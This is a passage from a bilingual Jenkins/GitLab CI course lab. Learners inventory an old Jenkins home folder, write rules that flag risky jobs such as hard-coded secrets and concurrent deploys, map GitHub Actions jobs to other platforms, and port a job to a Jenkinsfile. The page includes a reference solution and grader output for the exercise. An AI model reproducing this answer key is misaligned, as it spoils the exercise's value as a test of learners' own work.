  lệnh run      : 0 bước  =&gt;  giữ nguyên trong script của kho mã
  action (uses) : 
      actions/checkout@v4            =&gt;  Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone
      docker/login-action@v3         =&gt;  viết thành lệnh docker login / build / push trong script
      docker/build-push-action@v6    =&gt;  viết thành lệnh docker login / build / push trong script
  bí mật        : -
  lưu ý         : secrets.GITHUB_TOKEN do GitHub tự cấp — Jenkins/GitLab không có, phải tạo token thay
  điều kiện     : -
  environment   : -
  chống chạy chồng: -

[deploy]
  chạy trên     : runs-on ubuntu-24.04  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner
  chạy sau      : needs image  =&gt;  Jenkins: stage đứng sau | GitLab: needs:
  lệnh run      : 1 bước  =&gt;  giữ nguyên trong script của kho mã
  action (uses) : 
      actions/checkout@v4            =&gt;  Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone
      actions/upload-artifact@v4     =&gt;  Jenkins: archiveArtifacts | GitLab: artifacts:
  bí mật        : DEPLOY_SSH_KEY  =&gt;  tạo credentials (Jenkins) / biến CI (GitLab)
  điều kiện     : github.ref == 'refs/heads/main'
  environment   : production  =&gt;  cổng duyệt: Jenkins input | GitLab protected environment
  chống chạy chồng: "deploy-production"  =&gt;  Jenkins disableConcurrentBuilds | GitLab resource_group</div>
<p>This is a <strong>simulation</strong>, not a converter: it applies a small rule table set by this lesson and leaves unknown actions outside the table. Do not use it as a translation. It helps you not to forget a job, a secret or an approval gate while drawing the map. After reading the table, write <code>repo-mau/docs/ban-do-job.md</code> by hand:</p>
<pre><code class="language-text"># Bản đồ job: labflow-ci

| Job (GitHub Actions) | Chạy ở đâu | Cần gì | Sang Jenkins | Sang GitLab CI | Rủi ro |
|---|---|---|---|---|---|
| test | ubuntu-24.04 | Node 22, cache npm | stage Test; agent label linux có Node | job test; image node:22; cache | cache khai báo khác |
| image | ubuntu-24.04 | Docker, quyền ghi registry | stage Image; credentials của registry | job image; registry của GitLab | GITHUB_TOKEN không có ở nền khác |
| deploy | ubuntu-24.04 | environment production, DEPLOY_SSH_KEY | stage Deploy sau bước input; credentials | environment production, when manual, resource_group | hai lượt deploy chạy chồng |</code></pre>
<p>Last, the milestone checker: every job of the workflow must have a row with all six cells and no empty cell. Save it as <code>lab15/07-kiem-moc.mjs</code>:</p>
<pre><code class="language-javascript">// Usage: node 07-kiem-moc.mjs repo-mau/.github/workflows/ci.yml repo-mau/docs/ban-do-job.md
// Every job of the workflow must have a table row with 6 cells and no empty cell.
import fs from 'node:fs';
import yaml from 'js-yaml';

const wf = yaml.load(fs.readFileSync(process.argv[2], 'utf8'));
const dong = fs.readFileSync(process.argv[3], 'utf8').split('&#92;n').filter((l) =&gt; l.startsWith('|'));
let loi = 0;
for (const ten of Object.keys(wf.jobs)) {
  const o = dong.find((l) =&gt; l.split('|')[1]?.trim() === ten)?.split('|').slice(1, -1).map((x) =&gt; x.trim());
  if (!o) { console.log(&#96;THIẾU  &#36;{ten}: chưa có dòng nào&#96;); loi++; continue; }
  const trong = o.map((x, i) =&gt; (x ? null : i + 1)).filter(Boolean);
  if (o.length !== 6 || trong.length) { console.log(&#96;LỖI    &#36;{ten}: &#36;{o.length} ô, ô trống: &#36;{trong.join(',') || '-'}&#96;); loi++; } else console.log(&#96;ĐỦ     &#36;{ten}&#96;);
}
console.log(loi ? &#96;CHƯA ĐẠT: &#36;{loi} job&#96; : 'ĐẠT: mọi job đã có dòng đủ ô');</code></pre>
<p>Run <code>node 07-kiem-moc.mjs repo-mau/.github/workflows/ci.yml repo-mau/docs/ban-do-job.md</code>:</p>
<div class="out">ĐỦ     test
ĐỦ     image
ĐỦ     deploy
ĐẠT: mọi job đã có dòng đủ ô</div>
<p>And this is the output when you deliberately delete the <code>deploy</code> row and leave one cell of the <code>image</code> row empty, so you see that the checker catches it:</p>
<div class="out">ĐỦ     test
LỖI    image: 6 ô, ô trống: 3
THIẾU  deploy: chưa có dòng nào
CHƯA ĐẠT: 2 job</div>
<div class="callout ok"><p><strong>🎯 Done when</strong></p><ul><li>The checker prints <code>ĐẠT</code> on your topic's workflow and map</li><li>Every secret in the workflow appears in the "needs" or "risk" column</li><li>You can explain why each "to Jenkins" and "to GitLab CI" cell says what it says, or write "not known yet, will learn in lesson X.Y" with the reason</li></ul></div>
<h4>📤 Submit</h4>
<ul><li>repository link with the commit or tag of this milestone, containing <code>docs/ban-do-job.md</code></li><li>a screenshot or pasted output of the checker</li></ul>
<p>Paste the link into the submission box below this lesson, tick the "Done when" items, then mark the milestone as done.</p>

<h3>Run it for real on your Jenkins</h3>
<p>The parts above run with Node on your machine. This part runs on the Jenkins built in lesson 0.1. Create an API token for your user (Jenkins explains how on the <a href="https://www.jenkins.io/doc/book/using/remote-access-api/" target="_blank" rel="noopener">Remote Access API page</a>), put it in environment variables and call:</p>
<pre><code class="language-bash">export JENKINS_USER=ten-cua-ban
export JENKINS_TOKEN=token-vua-tao
curl -gs -u "$JENKINS_USER:$JENKINS_TOKEN" &#92;
  'http://127.0.0.1:8080/computer/api/json?tree=computer[displayName,numExecutors,offline]'
curl -gs -u "$JENKINS_USER:$JENKINS_TOKEN" &#92;
  'http://127.0.0.1:8080/api/json?tree=jobs[name,color]'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> the first command returns a JSON string with a <code>computer</code> array. The first element is usually the controller (the built-in node, its display name depends on the version) and then the agents you connected in lesson 1.2. Each element has <code>displayName</code>, <code>numExecutors</code> and <code>offline</code>. The second command returns a <code>jobs</code> array; if you have not created any job yet, the array is empty. <strong>Done when:</strong> you can read the number of executors of the built-in node. If it is not 0, that is the <code>chay-tren-controller</code> finding on your own Jenkins.</p></div>
<p>Then pass the real configuration of your lab through your inventory program. Copy only the three things you need to read. Do <strong>not</strong> copy <code>secrets/</code> or <code>credentials.xml</code>:</p>
<pre><code class="language-bash">mkdir kho-that
docker cp jgc-lab-jenkins-1:/var/jenkins_home/config.xml kho-that/config.xml
docker cp jgc-lab-jenkins-1:/var/jenkins_home/nodes kho-that/nodes
docker cp jgc-lab-jenkins-1:/var/jenkins_home/jobs kho-that/jobs
node kiem-ke.mjs kho-that</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not use Docker) — on your machine you should see:</strong> a table like the one for <code>kho-cu</code>, but with the real jobs and agents of your lab. The container name may differ from <code>jgc-lab-jenkins-1</code>: check with <code>docker ps</code>. If <code>jobs</code> does not exist yet, <code>docker cp</code> reports an error: create a job first (for example the Pipeline job <code>lab15-build</code> from the solution part). Pipeline-type jobs have no <code>assignedNode</code> in their XML, so the table prints <code>trong-script</code> for them. <strong>Done when:</strong> the program runs without error and each real job of yours has a row.</p></div>

<h3>🚀 Stretch challenge</h3>
<ul>
<li><strong>A seventh rule: unspread schedules.</strong> Jenkins' schedule syntax has the letter <code>H</code> (short for hash, a way to pick the minute automatically from the job name) so jobs do not all fire in the same minute. Write a rule <code>lich-khong-rai</code> that catches jobs with a schedule that does not use <code>H</code>. On <code>kho-cu</code> the correct result is only <code>labflow-old-report</code> (schedule <code>0 6 * * 1</code>).</li>
<li><strong>Go into folders.</strong> Change <code>doc-kho.mjs</code> to recurse into the <code>jobs/</code> subfolder of a folder. Be careful: a real folder has its own <code>config.xml</code> and its child jobs sit in <code>jobs/folder-name/jobs/</code>.</li>
<li><strong>Port the deploy job.</strong> Write a Jenkinsfile for <code>labflow-deploy-staging</code> that takes <code>staging-token</code> from credentials instead of a free environment variable. The right way is taught in lesson <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">4.2</a>; try a draft first, then compare.</li>
</ul>

<h3>✅ Reference solution (read only after you finish)</h3>
<h4>The six rules</h4>
<p>Replace the <code>LUAT</code> block in <code>kiem-ke.mjs</code> with the code below. The rest of the file stays the same.</p>
<pre><code class="language-javascript">// Each rule takes one job and returns true if the job breaks the rule.
const LUAT = {
  'da-tat': (j) =&gt; j.tat,
  // A job with no label while built-in still has executors ⇒ it can land on the controller.
  'chay-tren-controller': (j) =&gt; j.loai === 'project' &amp;&amp; j.canRoam &amp;&amp; kho.builtIn.executors &gt; 0 &amp;&amp; kho.builtIn.mode === 'NORMAL',
  // It asks for a label but no node satisfies it ⇒ it waits in the queue forever.
  'nhan-mo-coi': (j) =&gt; j.loai === 'project' &amp;&amp; !j.canRoam &amp;&amp; !kho.nodes.some((n) =&gt; khopNhan(j.nhan, n.labels)),
  // A secret-sounding variable name assigned a hard-coded value (not starting with $).
  'bi-mat-thang': (j) =&gt; /(PASSWORD|PASSWD|SECRET|TOKEN|API_?KEY)&#92;w*&#92;s*=&#92;s*["']?[^$"'&#92;s]/i.test(j.lenh),
  'khong-gioi-han-lich-su': (j) =&gt; j.giuBuild === null,
  'chay-chong-deploy': (j) =&gt; j.chayChong &amp;&amp; /deploy/.test(j.ten),
};</code></pre>
<p>Run <code>node kiem-ke.mjs kho-cu</code> again. Real output of the solution:</p>
<div class="out">built-in: 2 executor | node: agent-arm(1; arm64) agent-linux-1(2; linux,docker) agent-linux-2(1; linux)
job                     nơi chạy              lịch          giữ build  phát hiện
labflow-build           label:linux           H/5 * * * *   10         -
labflow-deploy-prod     label:linux           -             -          bi-mat-thang,khong-gioi-han-lich-su,chay-chong-deploy
labflow-deploy-staging  bat-ky                -             20         chay-tren-controller
labflow-nightly-image   label:linux &amp;&amp; docker H 2 * * *     -          khong-gioi-han-lich-su
labflow-old-report      label:linux           0 6 * * 1     -          da-tat,khong-gioi-han-lich-su
labflow-win-installer   label:windows         -             5          nhan-mo-coi</div>
<p>Four points that are often wrong:</p>
<ul>
<li><code>labflow-deploy-staging</code> is <strong>not</strong> hit by <code>bi-mat-thang</code>. It uses credentials; its command has only <code>$STAGING_TOKEN</code>, no assignment.</li>
<li><code>labflow-build</code> is clean on all six rules. It is the "good enough" sample job, and the first one you move.</li>
<li><code>labflow-old-report</code> is hit by both <code>da-tat</code> and <code>khong-gioi-han-lich-su</code>. These are two different things: a disabled job still leaves old history on disk.</li>
<li><code>labflow-deploy-prod</code> is hit by three rules. This is the job you put at the top of the fix list.</li>
</ul>
<h4>Jenkinsfile.build and ci/build.sh</h4>
<p>Each configuration tag of the freestyle job has a place in the Jenkinsfile:</p>
<table><thead><tr><th>In config.xml</th><th>In Jenkinsfile.build</th></tr></thead><tbody>
<tr><td><code>assignedNode</code> = <code>linux</code></td><td><code>agent { label 'linux' }</code></td></tr>
<tr><td><code>numToKeep</code> = 10</td><td><code>buildDiscarder(logRotator(numToKeepStr: '10'))</code> inside <code>options</code></td></tr>
<tr><td><code>concurrentBuild</code> = false</td><td><code>disableConcurrentBuilds()</code> inside <code>options</code>, to keep the old behaviour</td></tr>
<tr><td><code>SCMTrigger</code> spec <code>H/5 * * * *</code></td><td><code>pollSCM('H/5 * * * *')</code> inside <code>triggers</code></td></tr>
<tr><td><code>Shell</code> command</td><td><code>sh 'ci/build.sh'</code>: the command box becomes a file in the repo</td></tr>
<tr><td><code>ArtifactArchiver</code> + <code>onlyIfSuccessful</code></td><td><code>archiveArtifacts artifacts: '*.tgz'</code> inside <code>post { success { … } }</code></td></tr>
</tbody></table>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    buildDiscarder(logRotator(numToKeepStr: '10'))
    disableConcurrentBuilds()
  }
  triggers {
    pollSCM('H/5 * * * *')
  }
  stages {
    stage('Build') {
      steps {
        sh 'ci/build.sh'
      }
    }
  }
  post {
    success {
      archiveArtifacts artifacts: '*.tgz'
    }
  }
}</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
cd "$WORKSPACE"
npm ci
npm test
tar czf "labflow-$BUILD_NUMBER.tgz" src package.json</code></pre>
<p><strong>Note on <code>pollSCM</code> and checkout:</strong> <code>pollSCM(…)</code> only does something when the job takes its Jenkinsfile from SCM (Multibranch or "Pipeline script from SCM"), because only then is there a repository to poll. In the inline "Pipeline script" trial below it does nothing yet, and there is no checkout there either (so the trial command uses no repo file).</p>
<p>This is Groovy written by the lesson following the <a href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">Pipeline Syntax</a> page; it does not run in the lesson because the authoring machine has no Jenkins. What runs for real is the review of the shell box. Save <code>lab15/04-shellcheck.mjs</code>:</p>
<pre><code class="language-javascript">// Take the shell box of labflow-build into a file and let shellcheck review it; compare with the fixed version.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { docKho } from './doc-kho.mjs';

fs.mkdirSync('tmp', { recursive: true });
const goc = docKho('kho-cu').jobs.find((j) =&gt; j.ten === 'labflow-build').lenh;
fs.writeFileSync('tmp/build-goc.sh', goc + '&#92;n');

function soat(tep, them = []) {
  try {
    const ra = execFileSync('shellcheck', [...them, tep], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
    return ra || '(không có cảnh báo)';
  } catch (e) { return String(e.stdout); }
}
console.log('--- ô shell lấy từ config.xml (shellcheck -s bash)');
console.log(soat('tmp/build-goc.sh', ['-s', 'bash']).trimEnd());
console.log('--- ci/build.sh đã sửa');
console.log(soat(process.argv[2] ?? 'ci/build.sh').trimEnd());</code></pre>
<p>Run <code>node 04-shellcheck.mjs ci/build.sh</code>. Real output (shellcheck 0.11.0): the original command box has two real warnings, the fixed version is clean.</p>
<div class="out">--- ô shell lấy từ config.xml (shellcheck -s bash)

In tmp/build-goc.sh line 1:
cd $WORKSPACE
^-----------^ SC2164 (warning): Use 'cd ... || exit' or 'cd ... || return' in case cd fails.
   ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
cd "$WORKSPACE" || exit


In tmp/build-goc.sh line 4:
tar czf labflow-$BUILD_NUMBER.tgz src package.json
                ^-----------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
tar czf labflow-"$BUILD_NUMBER".tgz src package.json

For more information:
  https://www.shellcheck.net/wiki/SC2164 -- Use 'cd ... || exit' or 'cd ... |...
  https://www.shellcheck.net/wiki/SC2086 -- Double quote to prevent globbing ...
--- ci/build.sh đã sửa
(không có cảnh báo)</div>
<p>Finally run the grader on the folder that holds the solution <code>kiem-ke.mjs</code>, <code>Jenkinsfile.build</code> and <code>ci/build.sh</code>. Real output:</p>
<div class="out"> 1.00 / 1.0  Đếm đúng 6 job và 3 node
 2.00 / 2.0  Nơi chạy của 6 job
 1.50 / 1.5  chay-tren-controller đúng tập job
 1.50 / 1.5  nhan-mo-coi đúng tập job
 2.00 / 2.0  bi-mat-thang đúng, không báo nhầm job dùng credentials
 1.00 / 1.0  da-tat, khong-gioi-han-lich-su, chay-chong-deploy
 1.00 / 1.0  Jenkinsfile.build khớp config.xml (6 ý) + ci/build.sh qua shellcheck
TỔNG: 10.00 / 10</div>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> create a Pipeline job named <code>lab15-build</code>, paste Jenkinsfile.build into the "Pipeline script" box but temporarily change the line <code>sh 'ci/build.sh'</code> to <code>sh 'hostname &amp;&amp; touch thu.tgz'</code> (the trial repo has no <code>ci/build.sh</code>, and <code>archiveArtifacts</code> reports an error by default when no file matches the pattern). Click Build Now. The Console Output has a line like "Running on agent-name in …", then the machine name, then the artifact-saving step. <strong>Done when:</strong> the agent name is a machine carrying the label <code>linux</code>, not the built-in node, and <code>thu.tgz</code> shows in the build's artifact list.</p></div>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node kiem-ke.mjs kho-that</code> on the real configuration of your lab and write down on paper the three most dangerous things you see, or write "no jobs yet" if the lab is still empty.</li>
<li>In <code>kho-cu/jobs/labflow-deploy-prod/config.xml</code>, change <code>concurrentBuild</code> to <code>false</code> and run <code>hang-doi.mjs</code> again. Predict which line changes first. Then undo the change.</li>
<li>Edit <code>nodes/agent-linux-2/config.xml</code> so the label is <code>linux windows</code>, then rerun <code>kiem-ke.mjs</code> and <code>hang-doi.mjs</code>. How does the line <code>labflow-win-installer</code> change, and why is this the wrong fix? Then undo it.</li>
<li>Add the seventh rule from the stretch part and run the grader (after undoing step 3): does the score change?</li>
<li>Check the false alarm of <code>nhan-mo-coi</code> yourself: in <code>kho-cu/jobs/labflow-win-installer/config.xml</code> change <code>assignedNode</code> from <code>windows</code> to <code>agent-linux-1</code> (a real node name, so Jenkins can run this job), then rerun <code>kiem-ke.mjs</code> and <code>hang-doi.mjs</code>. Both still report orphan/STUCK even though real Jenkins would run it. This is the only false alarm of the rule: a node name is also a label, which <code>khopNhan</code> does not count. Then undo it.</li>
<li>Write the first three rows of <code>docs/ban-do-job.md</code> for your own topic.</li>
</ol><p><strong>Done when:</strong> step 2 shows the overlapping line gone; step 3 makes <code>win-installer</code> run on a Linux machine it cannot truly run on (so you understand why "fix it until nothing is stuck" is not always right); step 4 keeps the score at 10 because the extra rule is not in the rubric (true only if you undid step 3: if you leave <code>linux windows</code> in place, <code>labflow-win-installer</code> stops being an orphan label and the <code>nhan-mo-coi</code> item no longer matches the answer); step 5 shows the map is wrong in exactly one named place.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Inventory</span><span class="v">Walking through and recording what exists, where, and which secrets it holds, before changing anything.</span></div>
<div class="kv"><span class="k">Freestyle job</span><span class="v">A Jenkins job stored in <code>config.xml</code>, not in the repo.</span></div>
<div class="kv"><span class="k">Built-in node</span><span class="v">The node that runs on the controller itself; it should have 0 executors.</span></div>
<div class="kv"><span class="k">Label expression</span><span class="v">A condition that chooses machines, such as <code>linux &amp;&amp; docker</code>.</span></div>
<div class="kv"><span class="k">Orphan label</span><span class="v">A label a job asks for that no machine has; the job waits in the queue forever.</span></div>
<div class="kv"><span class="k">Exclusive mode</span><span class="v">The node only accepts jobs that ask for exactly its label.</span></div>
<div class="kv"><span class="k">Rubric</span><span class="v">Here, a program that grades you out of 10.</span></div>
<div class="kv"><span class="k">Milestone</span><span class="v">The part of the through-course project you submit after each chapter.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>With an inherited Jenkins, the first job is inventory: read the configuration, draw the map, rank the risks; fixing comes after.</li>
<li>Five common dangers sit right inside <code>config.xml</code>: running on the controller, orphan labels, hard-coded secrets, unlimited history, concurrent deploys.</li>
<li>A queue simulation shows the shape of a problem, but cannot replace measurements from a real Jenkins.</li>
<li>Making things safe has a price (executors, waiting time); once you know the price you can decide.</li>
<li>When you move a freestyle job to a Jenkinsfile, put the shell box into a file in the repo and let shellcheck review it.</li>
<li>Project Milestone 1 is the map of your topic's existing jobs: the base for every later milestone.</li>
</ul>

<h3>Sources and further reading</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Glossary</span><span class="lc-sub">Job, build, node, executor and label as Jenkins defines them; the rules the queue simulation follows.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, options, triggers and post: the directives used in Jenkinsfile.build.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Why builds should not run on the built-in node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/system-administration/backing-up/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Backing-up</span><span class="lc-sub">What lives in JENKINS_HOME and what to protect.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/remote-access-api/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Remote Access API</span><span class="lc-sub">Create an API token and use the JSON API with ?tree=.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Advisory 2024-01-24 (CVE-2024-23897)</span><span class="lc-sub">The project’s own account of the CLI file-read flaw.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/migration/jenkins/" target="_blank" rel="noopener">
  <span class="lc-ico">🔁</span>
  <span class="lc-body"><span class="lc-title">GitLab — Migrate from Jenkins</span><span class="lc-sub">GitLab’s own guide for moving Jenkins jobs, useful when you draw the map.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions documentation</span><span class="lc-sub">To compare back with the original workflow.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">The workflow linter used on repo-mau.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">The shell linter that reviewed the command box of labflow-build.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 1 · Bài 1.5 · Lab và Mốc dự án 1</span>
<h2>Trước khi sửa một Jenkins cũ, hãy kiểm kê nó: sáu job, ba máy, và những chỗ nguy hiểm nằm sẵn trong tệp cấu hình</h2>
<p class="lead">Lab này gom cả chương 1 vào một việc thật của tuần đầu thực tập: nhận một Jenkins cũ toàn job bấm tay, đọc cấu hình của nó, lập bản đồ, chỉ ra chỗ nguy hiểm rồi đưa một job sang Jenkinsfile. Học xong bạn có một chương trình kiểm kê tự viết, một bộ chấm 10 điểm chạy trên máy mình, và Mốc dự án 1: bản đồ job hiện có của đề tài bạn chọn.</p>
<p>Cần có trước: lab dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (thư mục <code>jgc-lab</code>, đã chạy <code>npm install js-yaml@4</code> như ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-2-lab">bài 0.2</a>), Node 22, Git, <code>shellcheck</code>. Windows: làm trong WSL (Linux chạy bên trong Windows). Bốn bài chương 1 là nền: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">1.1</a> (cái gì tương ứng với GitHub Actions), <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a> (controller, agent, executor, label), <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a> (JENKINS_HOME) và <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a> (freestyle với Pipeline).</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-0-3-doc-mot-workflow">GitHub Actions 0.3 — Đọc một workflow THẬT</a>: một workflow là tệp YAML nằm trong repo, đọc từ trên xuống là biết nó chạy gì ở đâu. Lab này không dạy lại. Nó dùng đúng thói quen đó cho một nền khác, nơi "workflow" lại nằm trong một thư mục trên máy chủ chứ không nằm trong repo.</p></div>

<h3>Bối cảnh: tuần đầu OJT, một thư mục tên kho-cu</h3>
<p>Tình huống giả định, rất hay gặp. Bạn vào dự án outsourcing (làm thuê cho khách hàng). Người phụ trách CI cũ đã chuyển dự án. Anh trưởng nhóm gửi bạn một thư mục sao chép từ máy chủ Jenkins và hỏi ba câu: có bao nhiêu job, mỗi job chạy ở đâu? Job nào đang nguy hiểm? Job nào nên chuyển sang Jenkinsfile trước?</p>
<p>Hãy nghĩ như người được giao tiếp quản một kho hàng. Việc đầu tiên không phải dọn kho. Việc đầu tiên là đi một vòng, đếm, ghi vào sổ cái nào để ở đâu, cái nào sắp hết hạn, cái nào dễ cháy. Dọn trước khi kiểm kê thì mất luôn bằng chứng.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Dựng kho cũ</span><span class="lz-d">Chạy một script tạo thư mục <code>kho-cu</code> giống JENKINS_HOME thu nhỏ: 6 job, 3 agent.</span></div><div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm kê</span><span class="lz-d">Viết chương trình đọc <code>config.xml</code> và thêm sáu luật phát hiện chỗ nguy hiểm.</span></div><div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Xem hàng đợi</span><span class="lz-d">Mô phỏng một buổi sáng đông việc, trước và sau khi sửa.</span></div><div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Chuyển một job</span><span class="lz-d">Đưa <code>labflow-build</code> sang Jenkinsfile và cho shellcheck soát ô lệnh.</span></div><div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Mốc dự án 1</span><span class="lz-d">Lập bản đồ job cho đề tài của chính bạn.</span></div></div>

<h3>Đề bài và yêu cầu</h3>
<p>Làm cho chương trình của bạn và thư mục bài làm đạt cả bảy yêu cầu. Không được sửa <code>kho-cu</code> để cho qua.</p>
<ol>
<li>Đếm đúng số job và số node (node là một máy trong Jenkins) của <code>kho-cu</code>.</li>
<li>Với mỗi job, in ra nơi chạy: đòi nhãn nào, hay "bất kỳ máy nào".</li>
<li>Phát hiện job có thể rơi vào built-in node (chính máy controller), dù controller lẽ ra không nên build.</li>
<li>Phát hiện job đòi nhãn mà không máy nào có. Nó sẽ nằm hàng đợi mãi mà không báo lỗi.</li>
<li>Phát hiện mật khẩu viết thẳng trong lệnh shell, nhưng <strong>không</strong> báo nhầm job đã dùng credentials (kho giữ bí mật của Jenkins).</li>
<li>Phát hiện thêm ba điều: job đã tắt, job không giới hạn số build giữ lại, job deploy cho phép chạy chồng.</li>
<li>Đưa job <code>labflow-build</code> sang <code>Jenkinsfile.build</code>, chuyển ô lệnh thành <code>ci/build.sh</code> qua được shellcheck.</li>
</ol>

<h3>Mã khởi đầu 1: dựng kho cũ</h3>
<p>Đứng trong <code>jgc-lab</code>, tạo thư mục <code>lab15</code> rồi lưu script dưới đây thành <code>lab15/00-dung-kho.sh</code>. Nó tạo ra một thư mục kiểu JENKINS_HOME thu nhỏ. Các tệp XML ở đây do bài viết tay để học, rút gọn từ cấu trúc mà bài <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a> và <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a> đã tả. Tệp thật do Jenkins sinh ra dài hơn nhiều. Tên miền <code>staging.labflow.local</code> và mật khẩu <code>mat-khau-gia-de-hoc</code> đều là chuỗi giả.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Dựng kho-cu/: bản rút gọn của một JENKINS_HOME cũ (viết tay để học, KHÔNG phải tệp Jenkins sinh ra).
set -euo pipefail
rm -rf kho-cu
mkdir -p kho-cu/nodes/agent-linux-1 kho-cu/nodes/agent-linux-2 kho-cu/nodes/agent-arm

cat &gt; kho-cu/config.xml &lt;&lt;'XML'
&lt;hudson&gt;
  &lt;numExecutors&gt;2&lt;/numExecutors&gt;
  &lt;mode&gt;NORMAL&lt;/mode&gt;
&lt;/hudson&gt;
XML

cat &gt; kho-cu/nodes/agent-linux-1/config.xml &lt;&lt;'XML'
&lt;slave&gt;
  &lt;name&gt;agent-linux-1&lt;/name&gt;
  &lt;numExecutors&gt;2&lt;/numExecutors&gt;
  &lt;mode&gt;NORMAL&lt;/mode&gt;
  &lt;label&gt;linux docker&lt;/label&gt;
&lt;/slave&gt;
XML
cat &gt; kho-cu/nodes/agent-linux-2/config.xml &lt;&lt;'XML'
&lt;slave&gt;
  &lt;name&gt;agent-linux-2&lt;/name&gt;
  &lt;numExecutors&gt;1&lt;/numExecutors&gt;
  &lt;mode&gt;NORMAL&lt;/mode&gt;
  &lt;label&gt;linux&lt;/label&gt;
&lt;/slave&gt;
XML
cat &gt; kho-cu/nodes/agent-arm/config.xml &lt;&lt;'XML'
&lt;slave&gt;
  &lt;name&gt;agent-arm&lt;/name&gt;
  &lt;numExecutors&gt;1&lt;/numExecutors&gt;
  &lt;mode&gt;EXCLUSIVE&lt;/mode&gt;
  &lt;label&gt;arm64&lt;/label&gt;
&lt;/slave&gt;
XML

for j in labflow-build labflow-nightly-image labflow-deploy-staging labflow-deploy-prod labflow-win-installer labflow-old-report; do
  mkdir -p "kho-cu/jobs/$j"
done

cat &gt; kho-cu/jobs/labflow-build/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.SCMTrigger&gt;
      &lt;spec&gt;H/5 * * * *&lt;/spec&gt;
    &lt;/hudson.triggers.SCMTrigger&gt;
  &lt;/triggers&gt;
  &lt;builders&gt;
